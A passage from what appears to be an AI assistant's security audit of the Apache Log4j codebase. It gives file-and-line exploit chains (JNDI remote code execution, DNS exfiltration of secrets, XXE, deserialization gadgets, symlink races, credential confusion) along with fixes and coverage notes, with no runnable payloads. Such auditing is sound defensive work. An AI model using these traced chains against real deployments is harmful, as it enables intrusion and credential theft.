3. If `filePermissions`, `fileOwner`, or `fileGroup` are configured, `FileManager.defineAttributeView` calls `path.toFile().createNewFile()` and then `FileUtils.defineFilePosixAttributeView(path, ...)`. Because these operate on the path rather than the open descriptor, an attacker can swap the path for a symlink between the open and the attribute call, causing `chmod`/`chown` to be applied to an arbitrary target.

**Why existing checks do not stop it.** There is no `NOFOLLOW_LINKS`, no file-key verification, and `FileManager.createParentDir` is empty (`:206-207`). POSIX attribute operations are performed on the path.

**Concrete fix.** Open with `LinkOption.NOFOLLOW_LINKS` (or a `SecureDirectoryStream`), verify the opened file is not a symlink and is the expected file via `fileKey`, and set permissions/owner through the open file descriptor where supported. Reject log directories that are world-writable.

---

### 13. **Low/Medium** — JNDI context pooling ignores configuration properties, causing credential confusion

**Location.**
- `log4j-core/src/main/java/org/apache/logging/log4j/core/net/JndiManager.java:79-104` (`getJndiManager` uses the constant `createManagerName()`), `:102-104`
- `log4j-core/src/main/java/org/apache/logging/log4j/core/appender/AbstractManager.java:106-127` (returns an existing manager and calls `updateData`), `:134-136` (default `updateData` does nothing)
- Use: `log4j-core/src/main/java/org/apache/logging/log4j/core/appender/mom/JmsManager.java:85-87` and `:241-249`

**Full exploit chain.**
1. Appender A creates a JNDI context with security principal/credentials A (for example, a JMS appender configured with `securityPrincipalName`/`securityCredentials`).
2. Appender B requests a JNDI context with different credentials B. `JndiManager.getJndiManager(properties)` calls `getManager(createManagerName(), ...)`, and `createManagerName()` is the same constant for every property set:
   ```java
   102:    private static String createManagerName() {
   103:        return JndiManager.class.getName() + '@' + JndiManager.class.hashCode();
   104:    }
   ```
3. `AbstractManager.getManager` finds the existing manager and calls `manager.updateData(data)`; `JndiManager` does not override `updateData`, so the new properties are discarded. Appender B's lookups run through Appender A's context, with A's credentials. Depending on which appender is created first, this is either a privilege escalation (low-priv code uses high-priv credentials) or a functional failure.

**Why existing checks do not stop it.** The manager name contains no configuration data, and the default `updateData` is a no-op.

**Concrete fix.** Include a hash of the JNDI properties in the manager name (never the raw credentials), or detect changed properties in `updateData` and close/recreate the context. Avoid sharing JNDI contexts across appenders with different security principals.

---

## CROSS-FILE CHAINS

Every multi-file chain I traced, with the hops:

1. **Message → JNDI RCE:** `pattern/MessagePatternConverter.java:127-135` → `lookup/StrSubstitutor.java:1104-1111` → `lookup/Interpolator.java:109-115, 220-222` → `lookup/JndiLookup.java:54-56, 70-75` → `net/JndiManager.java:171-173, 180` → LDAP/RMI/DNS provider.
2. **Nested lookup → DNS exfiltration:** `MessagePatternConverter.java:132` → `StrSubstitutor.java:1033-1047` (nested `${env:...}`) → `Interpolator.java:102, 221` → `EnvironmentLookup.java:36` → `JndiLookup.java:54-56` → `dns:` provider.
3. **Message → secret disclosure:** `MessagePatternConverter.java:127-135, 148-151` → `StrSubstitutor.java:1110` → `Interpolator.java:100-107, 126` → `EnvironmentLookup.java:36` / `SystemPropertiesLookup.java:44` / `ContextMapLookup.java:58` / `JmxRuntimeInputArgumentsLookup.java:35` / `WebLookup.java:105`.
4. **Runtime lookup in rolling file → JNDI/path traversal:** `appender/rolling/PatternProcessor.java:290-292` → `StrSubstitutor` → `Interpolator` → `JndiLookup` or `ContextMapLookup` → `RollingFileManager` file open.
5. **Runtime lookup in routing/HTTP/Kafka/async properties:** `RoutingAppender.java:226-228`, `HttpURLConnectionManager.java:95`, `KafkaManager.java:112-114`, `AsyncLogger.java:499-503` → `StrSubstitutor` → `Interpolator` → JNDI/context lookups.
6. **Untrusted XML config → XXE:** `ConfigurationSource.java:312-343` / direct use → `log4j-1.2-api/xml/XmlConfiguration.java:132-134, 159-166` → `Log4jEntityResolver.java:39-49` → external DTD/entity resolution → file read/SSRF.
7. **TLS configuration → MITM:** `SslConfigurationFactory.java:82-84` → `SslConfiguration.java:231-239` (hardcoded false) → `UrlConnectionFactory.java:70-74` / `ConfigurationSource.java:365-371` / `SmtpManager.java:344-350` / `SslSocketManager.java:137-143` → `LaxHostnameVerifier.java:34-37` or no endpoint identification.
8. **Failed trust store → fail-open:** `SslConfiguration.java:81-95` → `:97-109` → `:148-155` (default trust managers).
9. **Untrusted serialized event → nested gadget:** `FilteredObjectInputStream.java:38-46, 84-91` → `Log4jLogEvent.java:1000-1004` → `:1010-1017` → `:1019-1027` (`MarshalledObject.get`) → nested unfiltered `ObjectInputStream` → gadget.
10. **JMX → configuration → code execution:** `jmx/Server.java:134-188` → `jmx/LoggerContextAdmin.java:118-136` or `:192-201` → `ConfigurationFactory` → `config/xml/XmlConfiguration.java:284-310, 369-432` / `ScriptManager.java:120-140, 168-175` / `log4j-1.2-api/config/PropertiesConfiguration.java:441-469, 585-594` → RCE.
11. **Log4j 1 appender control bypass:** `bridge/AppenderAdapter.java:43-60, 74-76` → `AppenderSkeleton.java:113-116` → `WriterAppender.java:144-159, 169-185`; multi-filter chain: `bridge/FilterAdapter.java:41-55` → infinite loop.
12. **Build-time supply chain:** `.mvn/wrapper/MavenWrapperDownloader.java:55-63` → `:108-114` → `.mvn/wrapper/maven-wrapper.jar` → Maven wrapper execution.
13. **Credential leakage:** `KafkaManager.java:143-149` / `JmsManager.java:113-119` / `MongoDb4Provider.java:124-130` → `AbstractManager.java:64-68` (debug log) or `JmsManager.java:128-131` (error log) → persistent logs.
14. **XML injection:** `MapMessage.java:353-365` / `StructuredDataMessage.java:358-364` → XML log output → downstream XML parser.
15. **Deserialization DoS:** `FilteredObjectInputStream.java:48-56` → `SortedArrayStringMap.java:589-631` → `inflateTable(capacity)` at `:368-372` → OOM/AIOOBE.
16. **Symlink/TOCTOU:** attacker-writable log directory → `FileManager.java:192` / `RandomAccessFileManager.java:199` / `MemoryMappedFileManager.java:342` → target file write; `FileManager.java:202, 209-220` → `FileUtils.java:150-180` → chmod/chown on target.
17. **JNDI credential confusion:** `JmsManager.java:85-87, 241-249` → `JndiManager.java:98-104` → `AbstractManager.java:111-121` → shared context with the first appender's credentials.

---

## AUDIT COVERAGE

**Files examined:** all **1,284 file entries** in the supplied listing (the complete set given in the prompt, counted from the `FILE:` markers). No file outside the listing was available or considered.

**Subsystems covered:**
- **Log4j API / SPI:** `log4j-api` and `log4j-api-java9` — message types and factories, `ThreadContext`, `Marker`, `LogManager`, `AbstractLogger`, context/registry, status logging, property sources, `PropertiesUtil`, `FilteredObjectInputStream`, `SortedArrayStringMap`, stack location, unboxing, string utilities.
- **Log4j Core:** `log4j-core` and `log4j-core-java9` — appenders and managers (console, file, rolling, random-access, memory-mapped, socket/syslog, SMTP, HTTP, JMS, Kafka, JeroMQ, Cassandra, MongoDB, CouchDB, JDBC/JPA/NoSQL, async, routing, rewrite, failover), layouts and encoders (pattern, JSON/XML/YAML, GELF, HTML, RFC 5424, CSV, serialized), configuration (XML/JSON/YAML/properties, plugin system, scripting, status), filters, lookups and `StrSubstitutor`, `LoggerContext`, JMX, selectors, watchers, serialization, SSL/TLS, time and utility classes.
- **Log4j 1.2 bridge:** `log4j-1.2-api` — compatibility API, appender/layout/filter bridges, builders, properties and XML configuration, renderers, NDC/MDC, JMS renderer.
- **Adapters and integrations:** `log4j-slf4j-impl`, `log4j-slf4j18-impl`, `log4j-to-slf4j`, `log4j-jul`, `log4j-jpl`, `log4j-jcl`, `log4j-web`, `log4j-taglib`, `log4j-spring-boot`, `log4j-spring-cloud-config`, `log4j-kubernetes`, `log4j-docker`, `log4j-appserver`, `log4j-jmx-gui`.
- **Appenders and backends:** `log4j-flume-ng`, `log4j-cassandra`, `log4j-couchdb`, `log4j-mongodb3`, `log4j-mongodb4`, `log4j-jpa`, `log4j-jdbc-dbcp2`, `log4j-iostreams`, `log4j-layout-template-json`.
- **Build, benchmarks, and samples:** `.mvn/wrapper`, `log4j-perf`, the sample applications, and the supplied shell scripts.

**Vulnerability classes explicitly checked and not reported:**
- **Command injection:** no `Runtime.exec` or `ProcessBuilder` sink was found in the Java sources; the shell scripts are operator-invoked.
- **SQL injection in JDBC value binding:** `JdbcDatabaseManager` binds log values through `PreparedStatement` (`:748-762`, `:813-856`). SQL text is assembled from configuration identifiers and literal values (`:112-153`), so it depends on trusted configuration.
- **Classic XXE in `log4j-core`'s XML configuration:** DTD and external entities are disabled (`config/xml/XmlConfiguration.java:194-200`). XInclude remains enabled (`:216-247`) and is noted above as residual SSRF/local-file-inclusion risk for untrusted configuration.
- **Direct deserialization of `Log4jLogEvent`:** `readObject` rejects direct streams and requires the proxy (`Log4jLogEvent.java:782-784`); the proxy bypass is finding 5.
- **Weak randomness:** `UuidUtil` falls back to `SecureRandom` when no MAC address is available (`UuidUtil.java:72-75`).
- **Password wiping:** many paths use `sensitive=true` and zero `char[]` arrays after use; the remaining leaks are finding 9.
- **Memory corruption / native code:** no JNI or unsafe native memory access was found; the reflection-based `MemoryMappedFileManager.unsafeUnmap` is a GC workaround, not a memory-safety primitive.

Where a vulnerability depends on deployment (untrusted configuration, JMX exposure, attacker-writable log directory, or an application-level deserialization entry point), I have stated that precondition rather than assuming it.
